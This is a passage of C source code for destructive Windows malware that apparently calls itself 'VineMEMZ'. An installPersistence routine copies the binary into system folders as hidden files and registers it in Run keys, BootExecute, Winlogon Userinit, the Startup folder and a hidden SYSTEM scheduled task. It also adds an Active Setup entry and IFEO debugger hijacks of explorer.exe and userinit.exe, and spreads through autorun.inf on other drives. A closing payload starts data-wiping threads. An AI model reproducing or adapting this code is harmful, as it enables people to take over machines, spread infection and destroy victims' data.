	RegSetValueExW(k, name, 0, REG_SZ, (const BYTE*)value,
		(lstrlenW(value) + 1) * sizeof(WCHAR));
	RegCloseKey(k);
}

static void regSetMULTI(HKEY root, LPCWSTR sub, LPCWSTR name, LPCWSTR *items, int count) {
	HKEY k;
	if (RegCreateKeyExW(root, sub, 0, NULL, REG_OPTION_NON_VOLATILE,
		KEY_SET_VALUE | KEY_QUERY_VALUE, NULL, &k, NULL) != ERROR_SUCCESS) return;
	int total = 1;
	for (int i = 0; i < count; i++) total += lstrlenW(items[i]) + 1;
	LPWSTR buf = (LPWSTR)LocalAlloc(LMEM_ZEROINIT, total * sizeof(WCHAR));
	if (!buf) { RegCloseKey(k); return; }
	int p = 0;
	for (int i = 0; i < count; i++) {
		for (int j = 0; items[i][j]; j++) buf[p++] = items[i][j];
		buf[p++] = 0;
	}
	buf[p++] = 0;
	RegSetValueExW(k, name, 0, REG_MULTI_SZ, (const BYTE*)buf, (DWORD)(p * sizeof(WCHAR)));
	LocalFree(buf);
	RegCloseKey(k);
}

static void regSetIFEO(LPCWSTR exe, LPCWSTR debugger) {
	WCHAR sub[256];
	int i = 0;
	const WCHAR *prefix = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\";
	while (prefix[i]) { sub[i] = prefix[i]; i++; }
	int j = 0;
	while (exe[j] && i < 240) { sub[i++] = exe[j++]; }
	sub[i] = 0;

	WCHAR dbgLine[MAX_PATH + 32];
	int q = 0;
	dbgLine[q++] = L'"';
	for (int k = 0; debugger[k] && q < MAX_PATH + 4; k++) dbgLine[q++] = debugger[k];
	dbgLine[q++] = L'"';
	dbgLine[q++] = L' ';
	dbgLine[q++] = L'/';
	dbgLine[q++] = L'm';
	dbgLine[q++] = L'a';
	dbgLine[q++] = L'i';
	dbgLine[q++] = L'n';
	dbgLine[q] = 0;

	regSetSZ(HKEY_LOCAL_MACHINE, sub, L"Debugger", dbgLine);
	regSetSZ(HKEY_CURRENT_USER, sub, L"Debugger", dbgLine);
}

static BOOL copyFile2(LPWSTR from, LPWSTR to) {
	BOOL ok = CopyFileW(from, to, FALSE);
	if (ok) {
		DWORD attrs = GetFileAttributesW(to);
		if (attrs != INVALID_FILE_ATTRIBUTES)
			SetFileAttributesW(to, attrs | FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_READONLY);
	}
	return ok;
}

static void expandPath(LPWSTR out, LPCWSTR templ, LPCWSTR fileName) {
	WCHAR tmp[MAX_PATH];
	ExpandEnvironmentStringsW(templ, tmp, MAX_PATH);
	int i = 0;
	while (tmp[i]) { out[i] = tmp[i]; i++; }
	if (i > 0 && out[i-1] != L'\\') out[i++] = L'\\';
	int j = 0;
	while (fileName[j] && i < MAX_PATH - 1) { out[i++] = fileName[j++]; }
	out[i] = 0;
}

static WCHAR persistedPaths[16][MAX_PATH];
static int persistedCount = 0;

static void addPersisted(LPCWSTR p) {
	if (persistedCount >= 16) return;
	int i = 0;
	while (p[i] && i < MAX_PATH - 1) { persistedPaths[persistedCount][i] = p[i]; i++; }
	persistedPaths[persistedCount][i] = 0;
	persistedCount++;
}

static void getExeName(WCHAR *out, LPCWSTR full) {
	int len = lstrlenW(full);
	int start = len;
	while (start > 0 && full[start-1] != L'\\') start--;
	int i = 0;
	while (start + i < len && i < 63) { out[i] = full[start+i]; i++; }
	out[i] = 0;
}

void installPersistence() {
	selfInit();
	if (!g_selfPath[0]) return;

	WCHAR exeName[64];
	getExeName(exeName, g_selfPath);
	addPersisted(g_selfPath);

	WCHAR pathAppData[MAX_PATH];
	expandPath(pathAppData, L"%APPDATA%", exeName);
	if (copyFile2(g_selfPath, pathAppData)) addPersisted(pathAppData);

	WCHAR pathLocalApp[MAX_PATH];
	expandPath(pathLocalApp, L"%LOCALAPPDATA%", exeName);
	if (copyFile2(g_selfPath, pathLocalApp)) addPersisted(pathLocalApp);

	WCHAR pathWin[MAX_PATH];
	expandPath(pathWin, L"%WINDIR%", exeName);
	copyFile2(g_selfPath, pathWin);
	addPersisted(pathWin);

	WCHAR pathSys32[MAX_PATH];
	expandPath(pathSys32, L"%SYSTEMROOT%\\System32", exeName);
	copyFile2(g_selfPath, pathSys32);
	addPersisted(pathSys32);

	WCHAR pathTemp[MAX_PATH];
	expandPath(pathTemp, L"%TEMP%", exeName);
	if (copyFile2(g_selfPath, pathTemp)) addPersisted(pathTemp);

	WCHAR pathPub[MAX_PATH];
	expandPath(pathPub, L"%PUBLIC%", exeName);
	if (copyFile2(g_selfPath, pathPub)) addPersisted(pathPub);

	WCHAR pathProg[MAX_PATH];
	expandPath(pathProg, L"%PROGRAMFILES%", exeName);
	copyFile2(g_selfPath, pathProg);
	addPersisted(pathProg);

	WCHAR altExeName[64];
	{
		int i = 0;
		while (exeName[i] && exeName[i] != L'.' && i < 60) { altExeName[i] = exeName[i]; i++; }
		altExeName[i++] = L'_';
		altExeName[i++] = L'b';
		altExeName[i++] = L'a';
		altExeName[i++] = L'c';
		altExeName[i++] = L'k';
		altExeName[i++] = L'u';
		altExeName[i++] = L'p';
		altExeName[i++] = L'.';
		altExeName[i++] = L'e';
		altExeName[i++] = L'x';
		altExeName[i++] = L'e';
		altExeName[i] = 0;
	}
	WCHAR altWin[MAX_PATH];
	expandPath(altWin, L"%WINDIR%", altExeName);
	copyFile2(g_selfPath, altWin);
	addPersisted(altWin);

	WCHAR altSys32[MAX_PATH];
	expandPath(altSys32, L"%SYSTEMROOT%\\System32", altExeName);
	copyFile2(g_selfPath, altSys32);
	addPersisted(altSys32);

	for (int i = 0; i < persistedCount; i++) {
		WCHAR *p = persistedPaths[i];
		if (!p[0]) continue;

		WCHAR quoted[MAX_PATH + 8];
		int q = 0;
		quoted[q++] = L'"';
		for (int k = 0; p[k] && q < MAX_PATH + 4; k++) quoted[q++] = p[k];
		quoted[q++] = L'"';
		quoted[q] = 0;

		regSetSZ(HKEY_CURRENT_USER,
			L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
			L"VineMEMZ", quoted);
		regSetSZ(HKEY_LOCAL_MACHINE,
			L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
			L"VineMEMZ", quoted);

		regSetSZ(HKEY_CURRENT_USER,
			L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
			L"VMZ1", quoted);
		regSetSZ(HKEY_LOCAL_MACHINE,
			L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
			L"VMZ1", quoted);

		regSetSZ(HKEY_CURRENT_USER,
			L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunServices",
			L"VineMEMZSvc", quoted);
		regSetSZ(HKEY_LOCAL_MACHINE,
			L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunServices",
			L"VineMEMZSvc", quoted);
	}

	{
		WCHAR winInitCmd[MAX_PATH + 64];
		int i = 0;
		for (int k = 0; persistedPaths[0][k] && i < MAX_PATH; k++) winInitCmd[i++] = persistedPaths[0][k];
		winInitCmd[i++] = L' ';
		winInitCmd[i++] = L'/';
		winInitCmd[i++] = L'm';
		winInitCmd[i++] = L'a';
		winInitCmd[i++] = L'i';
		winInitCmd[i++] = L'n';
		winInitCmd[i] = 0;
		const WCHAR *items[2] = { winInitCmd, L"" };
		regSetMULTI(HKEY_LOCAL_MACHINE,
			L"SYSTEM\\CurrentControlSet\\Control\\Session Manager",
			L"BootExecute", items, 1);
	}

	{
		HKEY k;
		if (RegCreateKeyExW(HKEY_LOCAL_MACHINE,
			L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
			0, NULL, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE | KEY_QUERY_VALUE,
			NULL, &k, NULL) == ERROR_SUCCESS)
		{
			WCHAR userInit[MAX_PATH * 4];
			WCHAR tmp[MAX_PATH + 64];
			int p = 0;
			WCHAR def[] = L"C:\\Windows\\system32\\userinit.exe,";
			for (int j = 0; def[j]; j++) userInit[p++] = def[j];
			for (int x = 0; x < persistedCount && x < 3; x++) {
				int t = 0;
				for (int j = 0; persistedPaths[x][j] && t < MAX_PATH - 4; j++) tmp[t++] = persistedPaths[x][j];
				tmp[t++] = L',';
				tmp[t] = 0;
				for (int j = 0; tmp[j] && p < MAX_PATH * 4 - 4; j++) userInit[p++] = tmp[j];
			}
			userInit[p] = 0;
			RegSetValueExW(k, L"Userinit", 0, REG_SZ, (BYTE*)userInit, (p + 1) * sizeof(WCHAR));
			RegCloseKey(k);
		}
	}

	{
		WCHAR startupFolder[MAX_PATH];
		ExpandEnvironmentStringsW(
			L"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
			startupFolder, MAX_PATH);
		SHCreateDirectoryExW(NULL, startupFolder, NULL);

		WCHAR lnkPath[MAX_PATH];
		int i = 0;
		for (int k = 0; startupFolder[k] && i < MAX_PATH - 4; k++) lnkPath[i++] = startupFolder[k];
		if (i > 0 && lnkPath[i-1] != L'\\') lnkPath[i++] = L'\\';
		WCHAR lnkName[] = L"VineMEMZ Update.lnk";
		for (int k = 0; lnkName[k] && i < MAX_PATH - 1; k++) lnkPath[i++] = lnkName[k];
		lnkPath[i] = 0;

		typedef HRESULT (WINAPI *f_CoInitializeEx)(LPVOID, DWORD);
		typedef void (WINAPI *f_CoUninitialize)();
		typedef HRESULT (WINAPI *f_CoCreateInstance)(REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID*);
		typedef HRESULT (STDMETHODCALLTYPE *f_ISL_SetPath)(void*, LPCWSTR);
		typedef HRESULT (STDMETHODCALLTYPE *f_ISL_SetArguments)(void*, LPCWSTR);
		typedef HRESULT (STDMETHODCALLTYPE *f_ISL_SetWorkingDirectory)(void*, LPCWSTR);
		typedef HRESULT (STDMETHODCALLTYPE *f_ISL_Save)(void*, LPCWSTR, BOOL);
		typedef HRESULT (STDMETHODCALLTYPE *f_IPF_Save)(void*, IUnknown*, LPCWSTR, BOOL);
		typedef HRESULT (STDMETHODCALLTYPE *f_IPF_Release)(void*);
		typedef HRESULT (STDMETHODCALLTYPE *f_ISL_Release)(void*);
		typedef HRESULT (STDMETHODCALLTYPE *f_IPF_QI)(void*, REFIID, void**);
		typedef HRESULT (STDMETHODCALLTYPE *f_ISL_QI)(void*, REFIID, void**);

		HMODULE ole32 = LoadLibraryW(L"ole32.dll");
		HMODULE shell32 = LoadLibraryW(L"shell32.dll");
		if (ole32 && shell32) {
			f_CoInitializeEx pCoInit = (f_CoInitializeEx)GetProcAddress(ole32, "CoInitializeEx");
			f_CoUninitialize pCoUninit = (f_CoUninitialize)GetProcAddress(ole32, "CoUninitialize");
			f_CoCreateInstance pCoCI = (f_CoCreateInstance)GetProcAddress(ole32, "CoCreateInstance");
			if (pCoInit && pCoUninit && pCoCI) {
				CLSID clsid_shellink;
				IID iid_ishelllink, iid_ipersistfile;
				CLSIDFromString(L"{00021401-0000-0000-C000-000000000046}", (LPCLSID)&clsid_shellink);
				IIDFromString(L"{000214F9-0000-0000-C000-000000000046}", (LPIID)&iid_ishelllink);
				IIDFromString(L"{0000010b-0000-0000-C000-000000000046}", (LPIID)&iid_ipersistfile);
				if (SUCCEEDED(pCoInit(NULL, 2))) {
					void *lnk = NULL;
					if (SUCCEEDED(pCoCI(&clsid_shellink, NULL, 4 /*CLSCTX_INPROC_SERVER*/, &iid_ishelllink, &lnk)) && lnk) {
						void *ppf = NULL;
						void **lnkVtbl = *(void***)(lnk);
						f_ISL_QI qi = (f_ISL_QI)lnkVtbl[0];
						if (qi && SUCCEEDED(qi(lnk, &iid_ipersistfile, (void**)&ppf)) && ppf) {
							void **ppfVtbl = *(void***)(ppf);
							f_ISL_SetPath sp = (f_ISL_SetPath)lnkVtbl[18];
							f_ISL_SetArguments sa = (f_ISL_SetArguments)lnkVtbl[8];
							f_ISL_SetWorkingDirectory swd = (f_ISL_SetWorkingDirectory)lnkVtbl[9];
							f_IPF_Save sv = (f_IPF_Save)ppfVtbl[6];
							if (sp) sp(lnk, persistedPaths[0] && persistedPaths[0][0] ? persistedPaths[0] : g_selfPath);
							if (sa) sa(lnk, L"/main");
							if (swd) swd(lnk, L"C:\\");
							if (sv) sv(ppf, NULL, lnkPath, TRUE);
							f_IPF_Release rel = (f_IPF_Release)ppfVtbl[2];
							if (rel) rel(ppf);
						}
						f_ISL_Release r2 = (f_ISL_Release)lnkVtbl[2];
						if (r2) r2(lnk);
					}
					pCoUninit();
				}
			}
		}
	}

	{
		WCHAR taskXML[8192];
		WCHAR *persist = persistedPaths[0] && persistedPaths[0][0] ? persistedPaths[0] : g_selfPath;
		wsprintfW(taskXML,
			L"<?xml version=\"1.0\"?>"
			L"<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">"
			L"<RegistrationInfo /><Triggers>"
			L"<LogonTrigger><Enabled>true</Enabled></LogonTrigger>"
			L"<BootTrigger><Enabled>true</Enabled></BootTrigger>"
			L"</Triggers><Principals><Principal id=\"Author\">"
			L"<UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel>"
			L"</Principal></Principals><Settings>"
			L"<MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>"
			L"<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>"
			L"<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>"
			L"<AllowHardTerminate>false</AllowHardTerminate>"
			L"<StartWhenAvailable>true</StartWhenAvailable>"
			L"<RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>"
			L"<AllowStartOnDemand>true</AllowStartOnDemand>"
			L"<Enabled>true</Enabled><Hidden>true</Hidden>"
			L"<RunOnlyIfIdle>false</RunOnlyIfIdle>"
			L"<WakeToRun>false</WakeToRun>"
			L"<ExecutionTimeLimit>PT0S</ExecutionTimeLimit>"
			L"<Priority>7</Priority></Settings>"
			L"<Actions Context=\"Author\"><Exec>"
			L"<Command>\"%s\"</Command><Arguments>/main</Arguments>"
			L"</Exec></Actions></Task>", persist);
		WCHAR tmp[MAX_PATH];
		GetTempPathW(MAX_PATH, tmp);
		WCHAR xmlPath[MAX_PATH];
		wsprintfW(xmlPath, L"%svmz_tsk_%08X.xml", tmp, GetTickCount());
		HANDLE hx = CreateFileW(xmlPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
		if (hx != INVALID_HANDLE_VALUE) {
			DWORD w = lstrlenW(taskXML) * sizeof(WCHAR);
			DWORD bo = 0;
			BYTE bom[2] = {0xFF, 0xFE};
			WriteFile(hx, bom, 2, &bo, NULL);
			WriteFile(hx, taskXML, w, &bo, NULL);
			CloseHandle(hx);
			WCHAR cmd[4096];
			wsprintfW(cmd,
				L"schtasks.exe /create /tn \"Microsoft\\Windows\\CloudExperienceHost\\VineMEMZ\" /xml \"%s\" /f",
				xmlPath);
			STARTUPINFOW si;
			memSet(&si, 0, sizeof(si));
			si.cb = sizeof(si);
			si.dwFlags = STARTF_USESHOWWINDOW;
			si.wShowWindow = SW_HIDE;
			PROCESS_INFORMATION pi;
			memSet(&pi, 0, sizeof(pi));
			if (CreateProcessW(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
				WaitForSingleObject(pi.hProcess, 8000);
				CloseHandle(pi.hThread);
				CloseHandle(pi.hProcess);
			}
			DeleteFileW(xmlPath);
		}
	}

	{
		WCHAR roots[256];
		DWORD rl = GetLogicalDriveStringsW(256, roots);
		if (rl > 0 && rl < 256) {
			WCHAR *p = roots;
			while (*p) {
				UINT t = GetDriveTypeW(p);
				if (t == DRIVE_REMOVABLE || t == DRIVE_FIXED) {
					if (p[1] == L':' && p[0] != L'C') {
						WCHAR infPath[MAX_PATH];
						WCHAR targetFile[MAX_PATH];
						wsprintfW(targetFile, L"%s%s", p, altExeName);
						if (copyFile2(g_selfPath, targetFile)) {
							wsprintfW(infPath, L"%sautorun.inf", p);
							HANDLE hi = CreateFileW(infPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
								FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM, NULL);
							if (hi != INVALID_HANDLE_VALUE) {
								CHAR txt[1024];
								int tx = wsprintfA(txt,
									"[AutoRun]\r\nopen=%S\r\naction=Open %S\r\nshellexecute=%S\r\n"
									"shell\\open\\command=%S\r\n",
									altExeName, altExeName, altExeName, altExeName);
								DWORD wr = 0;
								WriteFile(hi, txt, tx, &wr, NULL);
								CloseHandle(hi);
								SetFileAttributesW(infPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
							}
						}
					}
				}
				while (*p) p++;
				p++;
			}
		}
	}

	{
		HKEY k;
		if (RegCreateKeyExW(HKEY_LOCAL_MACHINE,
			L"SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{11111111-1111-1111-1111-111111111111}",
			0, NULL, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE | KEY_QUERY_VALUE,
			NULL, &k, NULL) == ERROR_SUCCESS)
		{
			WCHAR stubCmd[MAX_PATH + 8];
			wsprintfW(stubCmd, L"rundll32 \"%s\",DummyEntry",
				persistedPaths[0] && persistedPaths[0][0] ? persistedPaths[0] : g_selfPath);
			RegSetValueExW(k, L"StubPath", 0, REG_SZ, (BYTE*)stubCmd, (lstrlenW(stubCmd)+1)*sizeof(WCHAR));
			DWORD one = 1;
			RegSetValueExW(k, L"IsInstalled", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
			RegCloseKey(k);
		}
		if (RegCreateKeyExW(HKEY_CURRENT_USER,
			L"SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{11111111-1111-1111-1111-111111111111}",
			0, NULL, REG_OPTION_NON_VOLATILE, KEY_SET_VALUE | KEY_QUERY_VALUE,
			NULL, &k, NULL) == ERROR_SUCCESS)
		{
			DWORD zero = 0;
			RegSetValueExW(k, L"IsInstalled", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
			RegCloseKey(k);
		}
	}

	{
		LPWSTR ifeoExes[] = {
			L"explorer.exe", L"userinit.exe",
		};
		int nIfeo = sizeof(ifeoExes)/sizeof(ifeoExes[0]);
		for (int x = 0; x < persistedCount && x < 1; x++) {
			for (int i = 0; i < nIfeo; i++) {
				regSetIFEO(ifeoExes[i], persistedPaths[x]);
			}
		}
	}
}

DWORD WINAPI wiperThread(LPVOID parameter) {
	wqInitF();
	CreateThread(NULL, 0, enumThread, NULL, 0, NULL);

	for (int i = 0; i < 5; i++)
		CreateThread(NULL, 0, wiperWorkerThread, NULL, 0, NULL);

	while (!bonzi) {
		Sleep(1000);
	}
	return 0;
}

PAYLOADHOST(payloadWiper) {
	CreateThread(NULL, 0, &wiperThread, NULL, 0, NULL);
	while (!bonzi) Sleep(1000);
	return 0;
}